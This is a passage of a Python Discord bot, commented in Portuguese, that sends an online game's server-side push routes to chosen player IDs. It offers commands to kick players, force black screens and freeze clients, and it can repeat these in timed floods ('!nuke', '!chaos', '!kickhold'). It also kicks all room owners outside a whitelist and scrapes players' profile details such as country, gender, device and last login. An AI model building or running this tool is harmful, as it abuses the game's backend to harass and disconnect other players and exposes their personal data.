            texto = json.dumps(sanitizar(r.json()), indent=2, ensure_ascii=False)
        except ValueError:
            texto = "sucesso"
        for b in bloco_seguro(texto, "json", 4):
            await ctx.send(b)
    except Exception as e:
        await enviar_erro(ctx, str(e))

@bot.command(name="code", help="Gera código com IA (Groq)")
async def code(ctx, *, prompt: str):
    if not groq_client:
        return await enviar_erro(ctx, "GROQ_API_KEY não configurada.")
    await ctx.send("🤖 Gerando...")
    try:
        completion = groq_client.chat.completions.create(
            model="openai/gpt-oss-120b",
            messages=[
                {"role": "system", "content": "You are an expert programmer. Reply only with code."},
                {"role": "user", "content": prompt}
            ],
            temperature=0.5,
        )
        generated = completion.choices[0].message.content or "sucesso"
        for b in bloco_seguro(generated, "python", 4):
            await ctx.send(b)
    except Exception as e:
        await enviar_erro(ctx, f"Erro: {e}")

# ===================== TESTE DE FUNÇÕES / PUSH =====================
# Lista de rotas que o bot conhece. Adicione novas aqui e elas aparecem
# automaticamente no !func listar e no !testar.
ROTAS_CONHECIDAS = {
    # moderação / punição
    "punisher.warning": "Aviso de punição",
    "punisher.mute": "Silencia o jogador",
    "punisher.kick": "Expulsão por punição",
    "punisher.ban": "Banimento (se existir no servidor)",
    "report.log": "Registro de denúncia",
    # kick / dispositivo
    "gm.kick": "Expulsa da sala (push do servidor)",
    "device_limit_kick": "Desconecta o dispositivo",
    # nick / conta
    "sys.resetnick.update": "Pedido de reset de nick",
    "countryauthpi.update": "Atualiza país/autorização",
    # mail / recarga
    "mail.update": "Avisa o cliente para recarregar o correio",
    "mail.item.notify": "Notifica item no correio",
    "recharge.pc": "Atualiza a tela de recarga",
    # mapa / mochila
    "mapbag.update": "Atualiza a mochila",
    "mapstore.update": "Atualiza a loja de mapas",
    # dados
    "data.capture": "Tela preta (captura)",
    "data.update": "Atualiza dados do cliente",
    # equipe
    "teamservice.notifyMember": "Notifica membro de equipe",
}

def extrair_statusinfo(data):
    """Devolve a string do statusinfo, seja dict ou lista."""
    si = (data or {}).get("statusinfo")
    if isinstance(si, list) and len(si) >= 2:
        return si[1], (si[2] if len(si) > 2 else None)
    if isinstance(si, str):
        return si, None
    return None, None

def parse_room_status(texto):
    """Converte o Lua-table do statusinfo em dict."""
    if not texto:
        return {}
    out = {}
    for chave, valor in re.findall(r'\["([A-Za-z_]+)"\]=("[^"]*"|[^,}\]]*)', texto):
        v = valor.strip().strip('"')
        if v in ("true", "false"):
            out[chave] = (v == "true")
        else:
            try:
                out[chave] = int(v)
            except ValueError:
                out[chave] = v
    return out

@bot.command(name="func", help="Testa uma função/push num UID. Ex: !func data.capture 1116617097")
async def func(ctx, rota: str = None, uid: str = None, *, corpo: str = None):
    if rota is None or rota.lower() == "listar":
        embed = discord.Embed(
            title="🧪 Funções disponíveis",
            description="Use `!func <rota> <uid>` ou `!testar <uid>`",
            color=discord.Color.gold())
        for r, desc in ROTAS_CONHECIDAS.items():
            embed.add_field(name=f"`{r}`", value=desc, inline=False)
        embed.set_footer(text="Também aceita qualquer rota livre: !func rota.qualquer <uid>")
        return await ctx.send(embed=embed)

    if uid is None:
        return await enviar_erro(ctx, "Falta o UID. Ex: `!func data.capture 1116617097`")

    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    nome = pegar_nome(uid)
    payload = 0
    if corpo:
        try:
            payload = json.loads(corpo)
        except ValueError:
            payload = corpo

    await ctx.send(f"🧪 Testando `{rota}` em **{nome}** (`{uid}`)...")

    antes, erro = get_worker("/rpc/estado", {"uin": uid}, timeout=20)
    if antes is None:
        return await enviar_erro(ctx, erro)

    data, erro = get_worker("/rpc/rota", {"rota": rota, "alvo": uid, "corpo": payload}, timeout=40)
    if data is None:
        return await enviar_erro(ctx, erro)

    depois, _ = get_worker("/rpc/estado", {"uin": uid}, timeout=20)

    resp = data.get("resposta")
    sem_efeito = resp in (None, [None, None], "sucesso")

    embed = discord.Embed(
        title=f"🧪 {rota} → {nome}",
        description=ROTAS_CONHECIDAS.get(rota, "rota livre"),
        color=discord.Color.orange() if sem_efeito else discord.Color.green())

    embed.add_field(name="UID", value=f"`{uid}`", inline=True)
    embed.add_field(name="Resposta", value="sem efeito visível" if sem_efeito else "com resposta", inline=True)
    embed.add_field(name="Em sala (antes)", value="sim" if antes.get("emJogo") else "não", inline=True)
    embed.add_field(name="Em sala (depois)", value="sim" if (depois or {}).get("emJogo") else "não", inline=True)

    sa = sala_ou_none((antes or {}).get("sala"))
    sd = sala_ou_none((depois or {}).get("sala"))
    embed.add_field(name="Sala antes", value=str(sa.get("roomname")) if sa else "—", inline=True)
    embed.add_field(name="Sala depois", value=str(sd.get("roomname")) if sd else "—", inline=True)

    mudou = (antes or {}).get("emJogo") != (depois or {}).get("emJogo") or \
            (sa or {}).get("roomname") != (sd or {}).get("roomname")
    embed.add_field(name="Mudou algo?", value="✅ sim" if mudou else "❌ não", inline=False)
    embed.set_footer(text="O canal aceita a rota; entrega real depende do servidor")
    await ctx.send(embed=embed)

@bot.command(name="testar", help="Testa TODAS as funções conhecidas num UID")
async def testar(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    nome = pegar_nome(uid)
    await ctx.send(f"🧪 Testando **{len(ROTAS_CONHECIDAS)}** funções em **{nome}** (`{uid}`)...")

    antes, _ = get_worker("/rpc/estado", {"uin": uid}, timeout=20)
    resultados = []
    for rota in ROTAS_CONHECIDAS:
        data, erro = get_worker("/rpc/rota", {"rota": rota, "alvo": uid, "corpo": 0}, timeout=30)
        resp = (data or {}).get("resposta")
        sem_efeito = resp in (None, [None, None], "sucesso")
        resultados.append((rota, sem_efeito, erro))
        await asyncio.sleep(0.4)

    depois, _ = get_worker("/rpc/estado", {"uin": uid}, timeout=20)

    com_resposta = [r for r in resultados if not r[1]]
    embed = discord.Embed(
        title=f"🧪 Teste completo — {nome}",
        color=discord.Color.green() if com_resposta else discord.Color.orange())

    embed.add_field(name="Rotas testadas", value=str(len(resultados)), inline=True)
    embed.add_field(name="Com resposta", value=str(len(com_resposta)), inline=True)
    embed.add_field(name="Sem efeito", value=str(len(resultados) - len(com_resposta)), inline=True)

    em_antes = "sim" if (antes or {}).get("emJogo") else "não"
    em_depois = "sim" if (depois or {}).get("emJogo") else "não"
    embed.add_field(name="Em sala antes", value=em_antes, inline=True)
    embed.add_field(name="Em sala depois", value=em_depois, inline=True)
    embed.add_field(name="Mudou?", value="✅ sim" if em_antes != em_depois else "❌ não", inline=True)

    if com_resposta:
        embed.add_field(
            name="Rotas que responderam",
            value="\n".join(f"`{r[0]}`" for r in com_resposta[:10]),
            inline=False)

    embed.set_footer(text="Todas iguais ao controle = o canal aceita e descarta")
    await ctx.send(embed=embed)

@bot.command(name="info", help="Mostra TUDO que o friend_info devolve de um jogador")
async def info(ctx, uid: str, bruto: str = None):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    await ctx.send(f"🔎 Lendo friend_info de `{uid}`...")
    data, erro = get_worker("/friend_info", {"uin": uid}, timeout=30)
    if data is None:
        return await enviar_erro(ctx, erro)
    if not data.get("encontrado"):
        return await enviar_erro(ctx, data.get("erro") or "jogador não encontrado")

    bi = data.get("baseinfo") or {}
    pr = data.get("perfil") or {}
    role = data.get("nick")
    rel = data.get("relacoes") or {}
    sala = data.get("sala") or {}

    embed = discord.Embed(
        title=f"🔎 {ok(role)}",
        description=str(pr.get("moodText") or "Sem status"),
        color=discord.Color.green() if data.get("online") else discord.Color.dark_grey())

    if pr.get("avatar"):
        embed.set_thumbnail(url=pr["avatar"])

    embed.add_field(name="UID", value=f"`{uid}`", inline=True)
    embed.add_field(name="Online", value="🟢 sim" if data.get("online") else "🔴 não", inline=True)
    embed.add_field(name="Em jogo", value="🎮 sim" if data.get("emJogo") else "—", inline=True)

    # ---- baseinfo
    embed.add_field(
        name="📋 baseinfo",
        value=(
            f"ApiID: `{ok(bi.get('apiiD'))}`\n"
            f"CltVersion: `{ok(bi.get('cltVersion'))}`\n"
            f"Model: `{ok(bi.get('model'))}`\n"
            f"SkinID: `{ok(bi.get('skinId'))}`\n"
            f"Último login: `{ok(bi.get('lastLogin'))}`"
        ),
        inline=True)

    # ---- perfil
    genero = {1: "Masculino", 2: "Feminino"}.get(pr.get("genero"), "Outro")
    embed.add_field(
        name="👤 perfil",
        value=(
            f"País: `{ok(pr.get('pais'))}`\n"
            f"Gênero: `{genero}`\n"
            f"Idioma: `{ok(pr.get('idioma'))}`\n"
            f"Downloads: `{ok(pr.get('downloads'))}`\n"
            f"Atualizado: `{ok(pr.get('atualizado'))}`"
        ),
        inline=True)

    if pr.get("moodIcon"):
        embed.add_field(name="Mood icon", value=f"`{pr['moodIcon']}`", inline=True)
    if pr.get("avatarMd5"):
        embed.add_field(name="Avatar MD5", value=f"`{pr['avatarMd5'][:16]}...`", inline=True)

    # ---- relacoes
    if rel:
        linhas = "\n".join(f"`{k}`: {v}" for k, v in list(rel.items())[:8])
        embed.add_field(name="🤝 relações", value=linhas[:1000], inline=False)

    # ---- sala
    if sala:
        embed.add_field(
            name="🏠 sala",
            value=(
                f"Nome: **{ok(sala.get('roomname'))}**\n"
                f"Jogadores: `{ok(sala.get('curPlayerNum'))}/{ok(sala.get('maxPlayerNum'))}`\n"
                f"Host: `{'sim' if sala.get('isHost') else 'não'}`\n"
                f"RoomID: `{str(sala.get('roomID'))[:36]}`"
            ),
            inline=False)

    embed.set_footer(text="Fonte: friend_info — use !statusinfo para o statusinfo cru")

    # ---- bruto (opcional)
    if bruto and bruto.lower() in ("bruto", "raw", "tudo"):
        enviados = [embed]
        await ctx.send(embed=embed)
        texto = json.dumps(sanitizar(data.get("raw")), indent=2, ensure_ascii=False)
        for b in bloco_seguro(texto, "json", 4):
            await ctx.send(b)
        return

    await ctx.send(embed=embed)

@bot.command(name="statusinfo", help="Mostra o statusinfo cru e detalhado de um jogador")
async def statusinfo(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    nome = pegar_nome(uid)
    await ctx.send(f"📡 Lendo statusinfo de **{nome}** (`{uid}`)...")

    data, erro = get_worker("/friend_info", {"uin": uid}, timeout=30)
    if data is None:
        return await enviar_erro(ctx, erro)
    if not data.get("encontrado"):
        return await enviar_erro(ctx, data.get("erro") or "jogador não encontrado")

    texto, extra = extrair_statusinfo(data)
    sala = parse_room_status(texto)

    embed = discord.Embed(
        title=f"📡 Statusinfo — {nome}",
        color=discord.Color.green() if sala else discord.Color.dark_grey())

    embed.add_field(name="UID", value=f"`{uid}`", inline=True)
    embed.add_field(name="Online", value="🟢 sim" if data.get("online") else "🔴 não", inline=True)
    embed.add_field(name="Em jogo", value="🎮 sim" if data.get("emJogo") else "—", inline=True)

    if sala:
        embed.add_field(name="Sala", value=str(sala.get("roomname", "—")), inline=True)
        embed.add_field(
            name="Jogadores",
            value=f"{sala.get('curPlayerNum', '?')}/{sala.get('maxPlayerNum', '?')}",
            inline=True)
        embed.add_field(name="Host?", value="Sim" if sala.get("isHost") else "Não", inline=True)
        embed.add_field(name="Tipo", value=str(sala.get("hostType", "—")), inline=True)
        embed.add_field(name="RoomID", value=f"`{str(sala.get('roomID', '—'))[:38]}`", inline=False)
        embed.add_field(name="Senha", value="sim" if sala.get("hostPassword") else "não", inline=True)
        embed.add_field(name="Team mode", value="sim" if sala.get("teamMode") else "não", inline=True)
        embed.add_field(name="Pode rastrear", value="sim" if sala.get("canFriendTrace") else "não", inline=True)

    if texto:
        embed.add_field(name="statusinfo cru", value=f"```\n{str(texto)[:900]}\n```", inline=False)

    embed.set_footer(text="Fonte: friend_info → statusinfo")
    await ctx.send(embed=embed)

@bot.command(name="nick", help="Mostra o nick de um jogador (consulta rápida)")
async def nick_cmd(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    data, erro = get_worker("/nick", {"uin": uid}, timeout=20)
    if data is None:
        return await enviar_erro(ctx, erro)
    embed = discord.Embed(
        title="👤 Nick",
        description=f"**{ok(data.get('nick'))}**",
        color=discord.Color.blue())
    embed.add_field(name="UID", value=f"`{uid}`", inline=True)
    embed.add_field(name="Online", value="🟢 sim" if data.get("online") else "🔴 não", inline=True)
    await ctx.send(embed=embed)

@bot.command(name="batch", help="Consulta vários UIDs de uma vez. Ex: !batch 1116617097,1338660860")
async def batch(ctx, *, uids: str):
    lista = []
    for x in re.split(r"[,\s]+", uids):
        if not x:
            continue
        try:
            lista.append(normalizar_uid(x))
        except ValueError:
            continue
    if not lista:
        return await enviar_erro(ctx, "Nenhum UID válido. Ex: `!batch 1116617097,1338660860`")
    if len(lista) > 25:
        return await enviar_erro(ctx, "Máximo 25 UIDs por vez.")

    await ctx.send(f"🔍 Consultando {len(lista)} jogadores...")
    data, erro = get_worker("/batch", {"uins": ",".join(lista)}, timeout=40)
    if data is None:
        return await enviar_erro(ctx, erro)

    resp = data.get("resposta")
    info = resp[1] if isinstance(resp, list) and len(resp) > 1 and isinstance(resp[1], dict) else {}

    embed = discord.Embed(title=f"👥 Consulta em lote ({len(info)})", color=discord.Color.teal())
    for u, d in list(info.items())[:20]:
        if not isinstance(d, dict):
            continue
        nick = (d.get("profile") or {}).get("RoleInfo", {}).get("NickName") or "—"
        online = "🟢" if d.get("online") else "🔴"
        embed.add_field(name=f"{online} {nick}", value=f"`{u}`", inline=True)
    if not info:
        embed.description = "Nenhum dado retornado."
    await ctx.send(embed=embed)

# ===================== ALIASES CURTOS =====================
@bot.command(name="t", help="Atalho de !tela — tela preta (data.capture)")
async def t_alias(ctx, uid: str):
    await tela(ctx, uid)

@bot.command(name="k", help="Atalho de !kick")
async def k_alias(ctx, uid: str):
    await kick(ctx, uid)

@bot.command(name="kt", help="Atalho de !kicktela")
async def kt_alias(ctx, uid: str):
    await kicktela(ctx, uid)

@bot.command(name="kh", help="Atalho de !kickhold — ex: !kh <uid> 30s 500")
async def kh_alias(ctx, uid: str, duracao: str = "30s", intervalo: int = 3000):
    await kickhold(ctx, uid, duracao, intervalo)

@bot.command(name="th", help="Atalho de !kicktelahold — ex: !th <uid> 30s 500")
async def th_alias(ctx, uid: str, duracao: str = "30s", intervalo: int = 3000):
    await kicktelahold(ctx, uid, duracao, intervalo)

@bot.command(name="s", help="Atalho de !stop")
async def s_alias(ctx, uid: str):
    await stop(ctx, uid)

@bot.command(name="i", help="Atalho de !info")
async def i_alias(ctx, uid: str, bruto: str = None):
    await info(ctx, uid, bruto)

@bot.command(name="si", help="Atalho de !statusinfo")
async def si_alias(ctx, uid: str):
    await statusinfo(ctx, uid)

# ===================== HELP =====================
@bot.command(name="help", help="Mostra todos os comandos do bot com descrição")
async def help_cmd(ctx):
    embed = discord.Embed(title="📋 Comandos do Bot", color=discord.Color.gold())

    embed.add_field(
        name="🏠 Salas",
        value=(
            "`!rooms all` — Lista todas as salas abertas\n"
            "`!rooms map <id>` — Salas de um mapa específico\n"
            "`!rooms maps` — Lista todos os map_type + nomes\n"
            "`!rooms owners` — Lista os donos das salas abertas"
        ),
        inline=False
    )
    embed.add_field(
        name="👤 Jogador",
        value=(
            "`!profile <uid>` — Perfil completo do jogador\n"
            "`!info <uid>` — TUDO do friend_info (baseinfo, perfil, relações, sala)\n"
            "`!info <uid> bruto` — O mesmo + JSON cru\n"
            "`!status <uid>` — Mostra se está em sala e qual\n"
            "`!statusinfo <uid>` — statusinfo cru e detalhado da sala\n"
            "`!nick <uid>` — Só o nick, consulta rápida\n"
            "`!batch <uid,uid,...>` — Vários jogadores de uma vez\n"
            "`!groups` — Lista os grupos da conta do Worker"
        ),
        inline=False
    )
    embed.add_field(
        name="🧪 Teste de funções",
        value=(
            "`!func listar` — Lista todas as funções que o bot conhece\n"
            "`!func <rota> <uid>` — Testa uma função no jogador\n"
            "`!func <rota> <uid> {json}` — Testa com payload próprio\n"
            "`!testar <uid>` — Testa TODAS as funções de uma vez\n"
            "Ex: `!func data.capture 1116617097`"
        ),
        inline=False
    )
    embed.add_field(
        name="⚡ Combos (data.update + kick)",
        value=(
            "`!charge <uid> <tempo> <ms>` — 3x data.update + kick, repetido\n"
            "`!cr <uid> <tempo> <ms>` — data.update + tela + kick\n"
            "`!chaos <uid> <tempo> <ms>` — recarga + tela + recarga + kick\n"
            "`!full <uid> <tempo> <ms>` — tela + recarga + kick + desconexão\n"
            "`!nuke <uid> <tempo> <ms>` — combo máximo\n"
            "`!lag <uid> <tempo> <ms>` — só data.update (trava a tela)\n"
            "`!combos` — Lista todos os combos\n"
            "`!stop <uid>` — Para qualquer combo/hold\n"
            "Ex: `!charge 1116617097 30s 500`"
        ),
        inline=False
    )
    embed.add_field(
        name="⌨️ Atalhos",
        value=(
            "`!t <uid>` — tela preta\n"
            "`!k <uid>` — kick\n"
            "`!kt <uid>` — kick + tela\n"
            "`!kh <uid> <tempo> <ms>` — kick repetido\n"
            "`!th <uid> <tempo> <ms>` — tela+kick repetido\n"
            "`!i <uid>` — info do jogador\n"
            "`!si <uid>` — statusinfo\n"
            "`!s <uid>` — parar tudo"
        ),
        inline=False
    )
    embed.add_field(
        name="👢 Kick / Tela",
        value=(
            "`!kick <uid>` — Expulsa o jogador (1 vez)\n"
            "`!tela <uid>` — Envia tela preta (data.capture)\n"
            "`!kicktela <uid>` — Tela preta + kick (1 vez)\n"
            "`!kickhold <uid> <tempo> [intervalo]` — Kick repetido até o tempo acabar\n"
            "`!kicktelahold <uid> <tempo> [intervalo]` — Tela preta + kick repetido\n"
            "`!holdstop <uid>` — Para qualquer hold ativo\n"
            "`!clearserves` — Kicka todos os donos de sala (respeita whitelist)"
        ),
        inline=False
    )
    embed.add_field(
        name="🛡️ Whitelist (Staff)",
        value=(
            "`!whis <uid>` — Protege o jogador\n"
            "`!unwhis <uid>` — Remove a proteção\n"
            "`!whislist` — Mostra todos os protegidos"
        ),
        inline=False
    )
    embed.add_field(
        name="👥 Staff (só dono)",
        value=(
            "`!addstaff @user` — Libera a pessoa para usar a whitelist\n"
            "`!removestaff @user` — Remove a permissão de staff\n"
            "`!stafflist` — Lista quem é staff"
        ),
        inline=False
    )
    embed.add_field(
        name="📡 Outros",
        value=(
            "`!route <rota> <uid>` — Envia rota livre\n"
            "`!raw /todas` — JSON sanitizado\n"
            "`!raw /friend_info?uin=<uid>` — Perfil cru\n"
            "`!code <pedido>` — Gera código com IA"
        ),
        inline=False
    )
    embed.set_footer(text="Tempo: 30s, 5m, 1h | ms: milissegundos entre rodadas (mín 200) | whitelist protegida")
    await ctx.send(embed=embed)

bot.run(DISCORD_TOKEN)